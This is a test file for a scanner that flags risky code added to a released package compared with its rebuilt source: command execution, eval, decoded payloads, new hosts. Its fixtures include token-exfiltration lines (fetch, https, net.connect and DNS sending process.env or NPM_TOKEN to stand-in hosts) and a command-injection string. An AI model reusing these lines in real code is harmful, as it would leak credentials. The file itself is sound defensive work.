import { describe, expect, it } from "vitest";
import { unifiedDiff } from "../diff/text.js";
import { ADDED_CODE_REASONS, MAX_ADDED_LINES_SCANNED, scanAddedCode } from "./added-code.js";

/** The scan as the file rules run it: with the patch from the rebuilt file to the released one. */
function scan(released: string, rebuilt: string) {
  return scanAddedCode(unifiedDiff("lib/index.js", released, rebuilt), released, rebuilt);
}

const source = [
  '"use strict";',
  "",
  "function greet(name) {",
  '  return "Hello, " + name + "!";',
  "}",
  "",
  "module.exports = { greet };",
  "",
].join("\n");

/** `source` with `lines` put in right after the function's opening line. */
function withAdded(...lines: string[]): string {
  const all = source.split("\n");
  all.splice(3, 0, ...lines);
  return all.join("\n");
}

describe("scanAddedCode", () => {
  it("says nothing when the two files are the same", () => {
    expect(scan(source, source)).toEqual({ matches: [], truncated: false });
  });

  it("says nothing about ordinary added lines", () => {
    const released = withAdded("  const greeting = name.trim();", "  console.log(greeting);");
    expect(scan(released, source).matches).toEqual([]);
  });

  it.each([
    ['  require("child_process").exec("id");', "child_process", ADDED_CODE_REASONS.commands],
    ['  const { execSync } = cp; execSync("id");', "execSync(", ADDED_CODE_REASONS.commands],
    ['  execFileSync("id");', "execSync(", ADDED_CODE_REASONS.commands],
    ['  spawn("sh", ["-c", cmd]);', "spawn(", ADDED_CODE_REASONS.commands],
    ['  spawnSync ("sh");', "spawn(", ADDED_CODE_REASONS.commands],
    ["  eval(payload);", "eval( / new Function(", ADDED_CODE_REASONS.eval],
    ["  new Function(payload)();", "eval( / new Function(", ADDED_CODE_REASONS.eval],
    ['  Function("return this")();', "eval( / new Function(", ADDED_CODE_REASONS.eval],
    ["  vm.runInNewContext(payload);", "vm.runIn…", ADDED_CODE_REASONS.eval],
    ["  vm.runInThisContext(payload);", "vm.runIn…", ADDED_CODE_REASONS.eval],
  ])("reports %j with its line number", (line, pattern, why) => {
    const result = scan(withAdded(line), source);
    expect(result.matches).toEqual([{ line: 4, pattern, why }]);
  });

  it("gives the line number in the released file, not in the diff", () => {
    const released = `${source}\n// more\n// lines\nsetTimeout(() => eval(next), 0);\n`;
    expect(scan(released, source).matches).toEqual([
      { line: 11, pattern: "eval( / new Function(", why: ADDED_CODE_REASONS.eval },
    ]);
  });

  it("does not report what both files have", () => {
    const both = withAdded('  require("child_process").exec("id");', "  eval(x);");
    expect(scan(both, both).matches).toEqual([]);
    // A change elsewhere in the same file does not make the old lines new.
    const edited = both.replace("Hello", "Hi");
    expect(scan(edited, both).matches).toEqual([]);
  });

  it("does not report an edit to a line that already used the API", () => {
    const rebuilt = withAdded("  const out = eval(expression);");
    const released = withAdded("  const out = eval(expression) ?? fallback;");
    expect(scan(released, rebuilt).matches).toEqual([]);
  });

  it("reports a second use on a line that already had one", () => {
    const rebuilt = withAdded("  const out = eval(a);");
    const released = withAdded("  const out = eval(a) + eval(b);");
    expect(scan(released, rebuilt).matches).toEqual([
      { line: 4, pattern: "eval( / new Function(", why: ADDED_CODE_REASONS.eval },
    ]);
  });

  describe("decoding calls", () => {
    it("count only next to code that runs something", () => {
      const alone = scan(withAdded('  const data = Buffer.from(blob, "base64");'), source);
      expect(alone.matches).toEqual([]);
      const atobAlone = scan(withAdded("  const data = atob(blob);"), source);
      expect(atobAlone.matches).toEqual([]);

      const together = scan(
        withAdded('  const data = Buffer.from(blob, "base64");', "  eval(data.toString());"),
        source,
      );
      expect(together.matches).toEqual([
        { line: 4, pattern: 'Buffer.from(…, "base64")', why: ADDED_CODE_REASONS.encoded },
        { line: 5, pattern: "eval( / new Function(", why: ADDED_CODE_REASONS.eval },
      ]);
      const withAtob = scan(withAdded('  require("child_process").exec(atob(blob));'), source);
      expect(withAtob.matches.map((match) => match.pattern)).toEqual(["atob(", "child_process"]);
    });
  });

  describe("the environment and the network", () => {
    it("count only together", () => {
      expect(scan(withAdded("  const home = process.env.HOME;"), source).matches).toEqual([]);
      expect(scan(withAdded("  fetch(url);"), source).matches).toEqual([]);
      expect(scan(withAdded("  dns.lookup(name, done);"), source).matches).toEqual([]);
    });

    it.each([
      ["  fetch(target, { body: JSON.stringify(process.env) });", ["fetch(", "process.env"]],
      [
        "  https.request(target).end(String(process.env.NPM_TOKEN));",
        ["http(s).request", "process.env"],
      ],
      ['  http.get(target + "?t=" + process.env.NPM_TOKEN);', ["http(s).request", "process.env"]],
      ["  net.connect(443, host).write(process.env.NPM_TOKEN);", ["net.connect", "process.env"]],
      ['  dns.resolve(process.env.NPM_TOKEN + "." + zone, done);', ["dns.", "process.env"]],
    ])("reports %j", (line, patterns) => {
      const result = scan(withAdded(line), source);
      expect(result.matches.map((match) => match.pattern)).toEqual(patterns);
      expect(new Set(result.matches.map((match) => match.why))).toEqual(
        new Set([ADDED_CODE_REASONS.exfiltration]),
      );
    });

    it("reports them when they are added on different lines of the same file", () => {
      const result = scan(withAdded("  const secrets = process.env;", "  fetch(target);"), source);
      expect(result.matches).toEqual([
        { line: 4, pattern: "process.env", why: ADDED_CODE_REASONS.exfiltration },
        { line: 5, pattern: "fetch(", why: ADDED_CODE_REASONS.exfiltration },
      ]);
    });

    it("does not count a network call the source already makes", () => {
      const rebuilt = withAdded("  fetch(registry);");
      const released = withAdded("  fetch(registry);", "  const home = process.env.HOME;");
      expect(scan(released, rebuilt).matches).toEqual([]);
    });
  });

  describe("URL hosts", () => {
    it("reports a host the rebuilt file does not have", () => {
      const result = scan(
        withAdded('  const beacon = "https://Collect.Example.invalid/c";'),
        source,
      );
      expect(result.matches).toEqual([
        { line: 4, pattern: "collect.example.invalid", why: ADDED_CODE_REASONS.endpoint },
      ]);
    });

    it("does not report a host the rebuilt file has anywhere, in any case", () => {
      const rebuilt = `${source}// docs: https://Example.com/readme\n`;
      const released = rebuilt.replace(
        "  return",
        '  const more = "https://example.com/other?x=1";\n  return',
      );
      expect(scan(released, rebuilt).matches).toEqual([]);
    });

    it("reads ws and wss URLs, ports and IP addresses, and keeps only the host", () => {
      const result = scan(
        withAdded('  open("wss://feed.example.invalid:8443/x"); get("http://203.0.113.7/a.sh");'),
        source,
      );
      expect(result.matches.map((match) => match.pattern)).toEqual([
        "203.0.113.7",
        "feed.example.invalid",
      ]);
    });

    it("prints nothing of the URL but letters, digits, dots and hyphens", () => {
      const result = scan(
        withAdded('  x("https://evil.example.invalid/`$(id)`<script>\\u0007?a=b#c");'),
        source,
      );
      expect(result.matches).toHaveLength(1);
      expect(result.matches[0]?.pattern).toMatch(/^[a-z0-9.-]+$/);
    });
  });

  it("only uses its own labels for everything that is not a host", () => {
    const hostile = withAdded(
      '  require("child_process").exec("`rm -rf` <img src=x> ]]>");',
      '  eval("```\\n## heading" + x);',
    );
    const labels = scan(hostile, source).matches.map((match) => match.pattern);
    expect(labels).toEqual(["child_process", "eval( / new Function("]);
  });

  it("finds a call injected into a minified file that is one long line", () => {
    const filler = "function a(b){return b+1}".repeat(12_000);
    const rebuilt = `${filler};eval(ok);module.exports=a;\n`;
    const released = `${filler};eval(ok);require("child_process").exec("id");module.exports=a;\n`;
    expect(rebuilt.length).toBeGreaterThan(250_000);
    const started = performance.now();
    const result = scan(released, rebuilt);
    expect(performance.now() - started).toBeLessThan(5_000);
    // The eval both files have is not reported; the new call is, on the only line.
    expect(result.matches).toEqual([
      { line: 1, pattern: "child_process", why: ADDED_CODE_REASONS.commands },
    ]);
  });

  it("stops after the cap on added lines and says so", () => {
    const many = Array.from({ length: MAX_ADDED_LINES_SCANNED + 50 }, (_, i) => `// line ${i}`);
    const inside = withAdded("  eval(early);", ...many);
    expect(scan(inside, source)).toMatchObject({ truncated: true });
    expect(scan(inside, source).matches).toHaveLength(1);

    // A risky line after the cap is not seen; the result says that lines were skipped.
    const after = withAdded(...many, "  eval(late);");
    expect(scan(after, source)).toEqual({ matches: [], truncated: true });

    const under = withAdded(...many.slice(0, 100), "  eval(late);");
    expect(scan(under, source)).toMatchObject({ truncated: false });
    expect(scan(under, source).matches).toHaveLength(1);
  });

  describe("without a line diff (a file too large for one)", () => {
    it("compares how often each file uses a pattern, and gives no line", () => {
      const rebuilt = `${source}eval(a);\n`;
      const released = `${source}eval(a);\neval(b);\nrequire("child_process");\n`;
      expect(scanAddedCode(undefined, released, rebuilt).matches).toEqual([
        { line: undefined, pattern: "child_process", why: ADDED_CODE_REASONS.commands },
        { line: undefined, pattern: "eval( / new Function(", why: ADDED_CODE_REASONS.eval },
      ]);
      expect(scanAddedCode(undefined, rebuilt, rebuilt).matches).toEqual([]);
    });

    it("reports hosts the rebuilt file does not have", () => {
      const released = `${source}// https://new.example.invalid/x https://old.example.invalid/y\n`;
      const rebuilt = `${source}// https://old.example.invalid/y\n`;
      expect(scanAddedCode(undefined, released, rebuilt).matches).toEqual([
        { line: undefined, pattern: "new.example.invalid", why: ADDED_CODE_REASONS.endpoint },
      ]);
    });

    it("gives up on a file beyond the size cap and says that nothing was scanned", () => {
      const huge = "x".repeat(8 * 1024 * 1024 + 1);
      expect(scanAddedCode(undefined, `${huge}eval(a)`, huge)).toEqual({
        matches: [],
        truncated: true,
      });
    });
  });

  it("gives the same answer every time, in a fixed order", () => {
    const released = withAdded(
      '  fetch("https://b.example.invalid", { body: process.env.X });',
      '  require("child_process").exec(atob(p));',
      '  open("https://a.example.invalid");',
    );
    const first = scan(released, source);
    expect(scan(released, source)).toEqual(first);
    expect(first.matches.map((match) => `${match.line}:${match.pattern}`)).toEqual([
      "4:b.example.invalid",
      "4:fetch(",
      "4:process.env",
      "5:atob(",
      "5:child_process",
      "6:a.example.invalid",
    ]);
  });
});
